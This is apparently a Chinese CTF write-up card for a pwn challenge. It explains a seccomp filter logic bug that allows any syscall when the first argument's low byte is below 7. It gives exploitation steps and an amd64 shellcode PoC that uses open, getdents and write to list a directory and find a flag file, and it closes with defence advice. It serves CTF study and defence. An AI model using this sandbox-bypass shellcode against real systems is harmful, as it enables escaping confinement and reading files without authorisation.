---
id: ctf-pwn-seccomp-arg0-low-byte-lt7-allow-all-open-getdents-ls-shellcode
title: seccomp BPF 兜底只查 args[0]&0xff：低字节 < 7 就 return ALLOW，任意系统调用只要首参低字节小（rdi=0x605000 → 0x00）即可通过 → open(".")+getdents(0x4e)+write 的 ls shellcode 列出 flag 文件名
type: scenario
domain: ctf
path: ctf/pwn
technique: seccomp-arg0-low-byte-lt7-allow-all-syscalls-ls-shellcode
tags:
- ctf
- pwn
- seccomp
- bpf
- logic-bug
- open
- getdents
- shellcode
- amd64
- sandbox-escape
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1433
  verified_at: '2026-12-20T17:03:26+08:00'
  notes: 已对照原文与 seccomp-tools dump/emu 截图核对：白名单 read/write/close/lseek/brk/exit_group/ioctl、args[0]&0xff<7 兜底放行与 open/getdents/write ls shellcode 一致；未复现
url: /docs/ctf/pwn/ctf-pwn-seccomp-arg0-low-byte-lt7-allow-all-open-getdents-ls-shellcode/
draft: false
kb_aliases:
- args[0]&0xff < 7 放行
- seccomp 只校验首参低字节
- seccomp-tools 发现规则漏洞
- open(".") getdents ls shellcode
- 读目录找 flag 文件名
- seccomp 逻辑漏洞
---

## 一句话结论

模拟器装的 seccomp 过滤在检查完 arch 与 sys_number（<0x40000000，拦 x32 号段）并逐条放行 read/write/close/lseek/brk/exit_group/ioctl 之后，对其它系统调用只做 `A = args[0]; A &= 0xff; if (A >= 7) return KILL; return ALLOW`：只要首参低 8 位 < 7，**任意**系统调用都被放行（原文：seccomp-tools 的模拟器清楚地表明，如果 args[0]&0xff < 7，我们就可以调用所有的系统调用）。利用时把 rdi 指向低字节为 0x00 的缓冲区地址（0x605000）调 `open(".")`（syscall 2），再用 `getdents`（0x4e）与 `write` 组成 ls shellcode，列出目录拿到 flag3 的文件名。

## 原理

- **规则来源**：原文用 `seccomp-tools dump` 反汇编模拟器（kvm.elf）的 seccomp BPF（原文图 6）；`seccomp-tools emu` 模拟显示“args[0]&0xff < 7 就能调用所有系统调用”。
- **BPF 逻辑（原文 dump 的语义）**：
  - `A = arch`；非 `ARCH_X86_64`（0xc000003e）→ return KILL；
  - `A = sys_number`；`if (A < 0x40000000) goto <下一条>` 否则 return KILL（挡住带 0x40000000 位的 x32 号段）；
  - 逐条比较并放行：read(0)、write(1)、close(3)、lseek(8)、brk(12)、exit_group(0xe7)、ioctl(0x10)（每条命中后 goto 到 allow 返回）；
  - 兜底分支：`A = args[0]; A &= 0xff; if (A >= 7) goto <KILL>; return ALLOW`。
- **缺陷**：这个按首参低字节的兜底判断本意可能是约束 fd（read/write 的 args[0] 是 fd 的小整数），但它对**所有** syscall 生效——syscall 号不限制，只看 args[0]&0xff 是否 < 7；KILL 只在低字节 ≥ 7 时发生。
- **利用**：`open(".")` 时 rdi 先被设为 0x605000（`mov rdi, 0x605000`，低字节 0x00 < 7）→ 放行；接着 `getdents` 的 args[0] 是 open 返回的 fd（小整数，如 3）→ 放行；`write(1, …)` 本就在白名单。由此拿到目录项（flag3 文件名），再读 flag3 文件。
- **背景**：受 seccomp 限制无法直接 execve 起 shell（execve 之后如 open 等系统调用会被这条规则的其它分支挡住/禁止），作者转而编写 ls shellcode。

## 触发条件

- 程序/模拟器加载了 seccomp 过滤器，其兜底判断用 `args[0] & 0xff < N` 形式放行。
- 能执行自定义 shellcode，且能控制 syscall 的首个参数（rdi）的低字节（如选缓冲区地址以 0x00 结尾）。
- 有可读目录与目标文件名（flag 文件在 cwd）。

## 利用步骤

1. 用 `seccomp-tools dump <binary>`（或 emu）读 BPF，找到兜底分支只查 `args[0]&0xff` 的放行逻辑。
2. 选一个低字节 0x00 的可写地址（如 0x605000）放字符串 "."（`mov [rdi], rax` 写 `0x2e`）。
3. `mov rax, 2; xor rsi, rsi; cdq; syscall` → open(".", O_RDONLY)，rdi=0x605000 低字节 0x00 通过检查。
4. `mov rax, 0x4e; mov rsi, 0x605000; cdq; mov dh, 0x10; syscall` → getdents（0x4e，长度 0x1000）读目录项。
5. `write(1, 0x605000, rax)` 输出，从中读 flag3 的文件名；再读该文件。

## PoC

```python
asm('''
        /* open('.') */
        mov rdi, 0x605000
        mov rax, 0x2e /* . */
        mov [rdi], rax
        mov rax, 2
        xor rsi, rsi
        cdq
        syscall

        /* getdents */
        mov rdi, rax
        mov rax, 0x4e
        mov rsi, 0x605000
        cdq
        mov dh, 0x10
        syscall

        /* write */
        mov rdi, 1
        mov rsi, 0x605000
        mov rdx, rax
        mov rax, 1
        syscall
    ''')
```

说明：以上为原文的 ls shellcode；原文未贴 seccomp-tools dump 的原始文本（图 6 为截图），本卡按截图语义转述规则。

## 变体与关联

- [[ctf-pwn-kvm-mmu-phys-offset-libc-adjacent-leak-argv-rop-mprotect-stack-shellcode]]：同一题的模拟器逃逸阶段（该 ls shellcode 的使用场景）。
- [[ctf-pwn-kvm-abi-pfree-len-ignored-dangling-mmu-table-forge-kernel-overwrite]]：同一题的内核阶段。
- [[ctf-pwn-custom-allocator-strlen-overflow-unlink-top-chunk-relocate-stack-shellcode]]：同一题的用户空间阶段。
- [[binary-pwn-sandbox-escape-seccomp-no-arch-check-i386-compat-execve]]：另一类 seccomp 规则缺陷（不校验 arch，用 i386 兼容号绕过）。
- [[binary-pwn-sandbox-escape-seccomp-arg-limit-sendfile-byte-loop-visible-shellcode]]：seccomp 参数限制类绕过的另一案例。
- 变体：把 `< 7` 换成其它阈值/其它参数位（args[1]、高低位偏移）同理；只查低字节时可用地址对齐（低字节 0）满足条件。

## 检测与防御

- 写 seccomp 规则时按 syscall 号逐条白名单（或不放行的默认 KILL），**不要**用 `args[0]&0xff < N` 这种对全部 syscall 生效的粗粒度兜底；需要限制 fd 时应在对应 syscall 分支单独校验。
- 用 seccomp-tools dump/emu 审计规则，确认默认返回是 KILL 而非 ALLOW。
- 出题/防御：把 flag 文件名设为不可预测，或让 flag 文件权限不可读，避免仅靠目录枚举即可继续。
